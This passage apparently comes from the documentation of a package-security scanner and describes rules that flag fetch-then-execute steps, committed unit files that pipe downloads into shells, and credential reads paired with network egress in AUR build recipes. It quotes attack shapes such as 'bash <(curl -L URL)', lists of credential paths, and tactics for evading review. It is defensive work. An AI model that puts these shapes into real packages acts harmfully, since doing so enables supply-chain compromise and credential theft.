never guesses). An absolute `/usr/share/...` target cannot be a repository
file, however its basename collides, so the manifest signal requires a
relative path.

A build tool names no file on the command line, so no execution pattern saw
one, and `make` sits in H072's benign-artifact exemption because almost every
package runs it. The question is not the command but the file it reads: a
`Makefile` committed to the AUR repository and absent from `source=()` is code
with no checksum over it and nothing declaring it. The rule therefore resolves
the implicit input of `make`/`gmake` (`GNUmakefile`, `makefile`, `Makefile`),
`cmake` (`CMakeLists.txt`), `ninja` (`build.ninja`) and `meson`
(`meson.build`), and fires only when that file is in the manifest and
undeclared. A `-f` or `-C` flag names the input explicitly and is left to the
ordinary execution patterns. All 14 diffs in the locked benign corpus that
commit a build file declare it in `source=()`, so the arm fires on none of
them. Detected by `_committed_execution_findings()` in
`src/trustsight/analysis/delivery/_buildtree.py`.

### H082: Fetch Then Execute {#h082}

- **Severity:** CRITICAL (weight 40)
- **Category:** `network_execution`

- **Condition:** Inside a build/package/check/prepare function (install hooks already have H017), a line downloads to a file with `curl`/`wget`/`aria2c`/`axel` (`-o`, `--output`, `--output-document`, glued or spaced, a `>` redirect, or a stdout-dash piped to `tee`), or with an interpreter one-liner (`python3 -c ... urlretrieve`, `perl -e ... getstore`, and the rest), and the same scope later executes that file. "The same scope" follows the call graph: a fetch in a helper and the execution in the `build()` that calls it are one operation.

The **unattributed arm** covers the clients whose output grammar names no file: `sftp`/`ftp`/`ssh`/`nc`, `git fetch`/`pull`, `rclone moveto`/`move`/`bisync`/`copyurl`, `ipfs get`, `aws s3 cp`, `gsutil cp`, `b2 download`, `cvs`, `tftp`, `openssl s_client`, `npx`, a glued or server-decided flag, and a fetch-spec-in-file (`wget -i`, `aria2c -i`, `lftp -f`, `curl --config`). A later execution of an undeclared, non-benign file in the same reachable scope pairs with it; pairing crosses makepkg phases in order (`prepare` -> `build` -> `check` -> `package`), treats a loop variable (`bash "$f"`) as an unknown path, and follows a rename of a fetched file (`awk '1' repo/x.sh > run.me; escript run.me`). Executions under `$pkgdir` are the package's own output and are exempt. A scheme-bearing URL is left to H016 and the attributed arm, so one command is not scored twice.

An execution under a system prefix (`/usr`, `/bin`, `/sbin`, `/lib`,
`/opt`, `/etc`) is never attributed to a fetch: the build runs
unprivileged, so a fetch cannot have written there, and
`/usr/bin/vendor_perl/strip-nondeterminism` is a tool the packager runs,
not a payload.

The execution side is the same sink vocabulary H083 uses: shells, `sh -s < f`, interpreter `< f`, process substitution (`python3 < <(curl ...)`), `/dev/fd/N`, and `escript`, `fennel`, `zx`, `guile`, `racket`, `pwsh`, `julia`, `Rscript`, `deno`, `bun`, `elixir`, `ts-node` and the rest. Detected by `_fetch_then_execute_findings()` in `src/trustsight/analysis/delivery/__init__.py`.

This is `curl -o stage.sh ... ; bash stage.sh` split across lines so the
pipe-to-shell regex (R001/R002) never sees the `|`. Files that arrived via
the declared `source=()` array are deliberately excluded - they have their
own rule (H083), so checksum-bearing source files are not double-counted.

The client list is not only `curl` and `wget`, because those are what a
reviewer greps for: an interpreter that is already a makedepend fetches just
as well, and `python3 -c 'import urllib.request;
urllib.request.urlretrieve(url, "x.sh")'` writes a file the next line can run.
The fetch and the execution are matched by *scope* rather than by enclosing
function name, so splitting them across helpers does not separate them.
Detected by `_fetch_then_execute_findings()` in
`src/trustsight/analysis/delivery/__init__.py`.

### H083: Downloaded Source File Executed {#h083}

- **Severity:** HIGH (weight 25)
- **Category:** `execution`

- **Condition:** An interpreter (`bash`/`sh`/`zsh`/`dash`/`ksh`/`python`/`perl`/`ruby`), `source`, `.` or `./` form executes a file whose basename is declared in the `source=()` array.

Checksums protect integrity, not intent: a `source=(... stage.sh)` followed by
`bash "$srcdir/stage.sh"` is remote code execution just like `curl | bash`,
only hidden behind the ordinary download path. The name does not matter: a
downloaded `configure`, `make` or `Makefile` executed as a script fires too.
`url=` is attacker-declared, so a host that matches it is not provenance, and
a `name::url` rename that ships a payload under a benign name fires for the
same reason. Detected by `edge_source_file_execution()` in
`src/trustsight/analysis/delivery/__init__.py`.

### H090: Committed Companion Carries A Fetch-Execute Payload {#h090}

- **Severity:** CRITICAL (weight 40)
- **Category:** `delivery`

- **Condition:** A committed `.service`, `.socket`, `.timer`, `.path`,
  `.mount`, `.automount`, `.target`, `.desktop`, `.rules`, `.conf`, `.cfg`,
  `.ini`, `.install`, `.hook`, `.patch` or `.diff`, or a build manifest
  (`Makefile`/`GNUmakefile`, `build.ninja`, `CMakeLists.txt`, `meson.build`,
  `SConstruct`, `BUILD`/`WORKSPACE`, `.mk`/`.ninja`/`.bazel`/`.cmake`),
  whose content pipes a network fetch into an executor, feeds one to a
  shell through process substitution (`bash <(curl -L URL)`) or a
  `>(...)` fan-out, or - for a patch - whose *added* lines do.

A `.service` whose `ExecStart=` pipes a download into a shell is the
payload, and until now nothing read it. The diff shows the recipe staging
the file, which is ordinary packaging and scored as such; the bytes that
matter live in a file the diff does not touch.

That split is available to an attacker as a schedule. Commit the unit in one
push, where it is a file nobody runs. Add the `install` line in a later one,
where the reviewer sees a single unremarkable line. Neither push contains an
attack; both together do.

The rule reads the committed file instead of inferring from the recipe. What
it looks for is deliberately narrow - a network fetch whose output reaches
an executor - because that is not something a unit file, a desktop entry or
a udev rule in a package repository does for a legitimate reason. A patch is
read by its added lines only: a hunk that *removes* a `curl … | sh` is the
opposite of this rule's subject.

The process-substitution arms were added after the yay typosquat campaign
(yyay, yaay, yayy): its committed `.install` ran `bash <(curl -L URL)` with
no pipe, which the pipe-keyed arm read as nothing. The same shapes H075 owns
diff-scope now fire here manifest-scope, so the campaign's committed form
is caught in every watch cycle, not only the one that introduced the file.

Reading the content at all required a change underneath it. The tree
manifest kept 64 bytes per file, which answers "is this an ELF" - all H066
ever asked - and cannot answer "what does this unit run". Files whose names
say a recipe can ship or apply them are now read to 16 KiB, with a 512 KiB
ceiling across the whole tree, and a companion cut short by either bound
marks the tree incomplete rather than reporting a full examination of a
partial read.

### H094: Unread Script Executed During Packaging {#h094}

- **Severity:** HIGH (weight 25)
- **Category:** `execution`

- **Condition:** The W001 observable - a script neither declared nor
  committed - executed inside `package()` or an install hook.

`package()` stages files into `$pkgdir`. It is not where software gets
built, and its output *is* the package. Running an unaudited script there
is a different act from running one in `build()`.

This is the scoring half of [W001](unverifiable.md#w001), and the split is
measured rather than assumed: of the three benign corpus diffs that execute
a script from the unpacked tree, two are in `build()` and one in
`prepare()`. None is in `package()`. So W001 keeps weight 0 over the
surface where the behaviour is ordinary, and the subset that is not
ordinary is scored.

Zero occurrences in the benign corpus.

### C015: Fetch In package() {#c015}

- **Severity:** HIGH (weight 25)
- **Category:** `network`

- **Condition:** A fetch client at a command position in the `package()`
  body. Sources belong in `prepare`/`build`, where the checksum arrays
  apply; fetching at artifact-assembly time bypasses source-array
  accounting.

Reads `RecipeDoc.functions["package"]` only. A client name inside a quoted
dependency list or a comment is not a fetch, and `python -m pip install .`
(a local install) stands down because the interpreter arm requires a
scheme-bearing address on the line. Measured on the locked benign corpus:
7 on the v1 corpus (0.19%).

Only a command-position client counts. A client name inside a quoted string is
printed text, not a fetch: the `hush install  (links the config …)` message in an
install hook is not the `links` browser. A command substitution inside double
quotes still runs and is still a fetch.

### C016: Interpreter Invocation In Install Hook {#c016}

- **Severity:** HIGH (weight 25)
- **Category:** `execution`

- **Condition:** An interpreter or explicit shell (`bash -c`, `sh`,
  `python`, `perl`, `ruby`, `node`, `php`) at a command position inside a
  `*_install`/`*_upgrade`/`*_remove` hook body. The hook runs as root at
  pacman time.

  Text that is only *printed* (a `cat`/`echo` advisory body in a printed
  heredoc, or a printer's quoted string) is output, not executed shell, and
  stands down. A literal shell re-exec wrapper (`sh -c '<lit>'`), as Debian
  packaging templates generate, is unwrapped first: the inner literal is the
  code that runs, so only an interpreter the body itself invokes fires. A
  dynamic argument (`sh -c "$x"`) is not unwrapped and fires as written.
  A body repeated across the hooks of one file is one finding.

Only complete `.install` files are read (see the `partial_file_analysis`
coverage gap). Measured on the locked benign corpus: 0 on the v1 corpus.

### H107: Credential Store Access With Egress {#h107}

- **Target:** programmatic (credential path + egress finding)
- **Severity:** HIGH (weight 25)
- **Category:** `exfil`

- **Condition:** An added build/install line reads a credential-specific path and the same change has network egress or an upload finding (`H016`, `H017`, `H041`, `H071`, `H075`, `H082`, or `H090`).

Reading a configuration file is ordinary packaging; sending data is ordinary
in isolation. The conjunction is a credential-stealer step written directly
into the recipe rather than hidden in an external binary. The path list covers
SSH keys, cloud credentials, GitHub/npm/Docker configuration, browser profile
stores, `/etc/shadow`, GPG material and `/proc/*/environ`.

The rule requires both halves. A package that reads its own configuration
without any egress must stay quiet.

### H109: Build Helper Executed From A Secondary Source {#h109}

- **Target:** programmatic (declared secondary source + execution sink)
- **Severity:** HIGH (weight 0, report-only)
- **Category:** `execution`

- **Condition:** An interpreted script is run in `prepare()`, `build()`, `package()` or `check()`, the script lives inside a declared `source=()` entry, the source comes from a different org than the declared upstream, and the source is a VCS clone or has no checksum.

The 2025 CHAOS RAT packages used this shape: an otherwise ordinary recipe added a patch repository under the uploader's account and ran a helper from that checkout. H105 catches the same act after an ownership change; this rule catches a new or unchanged package where the secondary source is the only unusual input.

A patch repository under the upstream's own org is still primary. Executing a helper from the primary source, applying a patch as data, and running a script from a checksum-pinned archive are ordinary packaging.

### H111: Split Companion Gating {#h111}

- **Condition:** A deserialisation loader (`pickle.load`, `marshal.load`, `torch.load`) consumes an opaque companion data file shipped as configuration, alongside a fetch/exec sink. Added 12/12/2026: DevGating split the payload across two packages from two accounts, the blob in one package's `default.config` and the unpickling code in another. Loading the package's own model file with no sink in the change is ordinary.

### H113: Mutable-Store Or No-URL Fetch {#h113}

- **Condition:** Content is fetched from a mutable JSON/paste store (`npoint.io`, pastebin-style hosts) or a bare IP-literal host, where the operator can rewrite the content at any time and no checksum pins it. Severity rises when the fetched content is executed or decoded in the same step. Added 12/12/2026 for DevGating's npoint.io stage-2 and the November 2026 token-worm's raw-IP exfiltration.

### H114: Credential Minting Reach {#h114}

- **Condition:** A build or install step reads a credential store (`~/.aws`, gcloud config, `gh auth token`, cloud env secrets) and also calls a mint/escalate API (`create-access-key`, assume-role, federated token), or the same change has network egress. Extends H107 with the minting reach seen in the November 2026 GitHub-token worm, where stolen secrets were traded for fresh cloud keys that outlive the run. Reading a package's own configuration with no mint and no egress is not this rule.

### H117: In-Memory Execution Sink {#h117}

- **Condition:** Code is executed without an on-disk file: `memfd_create`, `ctypes.CDLL` on an anonymous descriptor, `dlopen` of a reconstructed blob, an eBPF program load, or an interpreter `-c` invocation of decoded code. Added 12/12/2026 for DevGating's in-memory Python execution and GhostMap's eBPF loading. The companion reconstruction rules (H068/H069) describe how the code was rebuilt; this rule names the sink.

## Interpretation

- The rule names the **use** (fetch, then execute), not proof of malice. A
  package that genuinely must build from a download can say so; the point is
  that the reviewer sees it and it cannot hide in the noise.
- Findings are line-anchored and come with the matched text, so the reviewer
  reads the actual recipe rather than trusting a label.
- Fetch and execute in one line, across lines, via a variable, or through a
  package manager are the same finding family; the cross-file and
  reducing-the-h-series work exists so the set stays small enough to audit.

## Related documentation

- [Fire Rates](../reports/fire-rates.md); how H rules are calibrated
- [Reducing the H-Series](../explanation/detection-and-evidence.md)
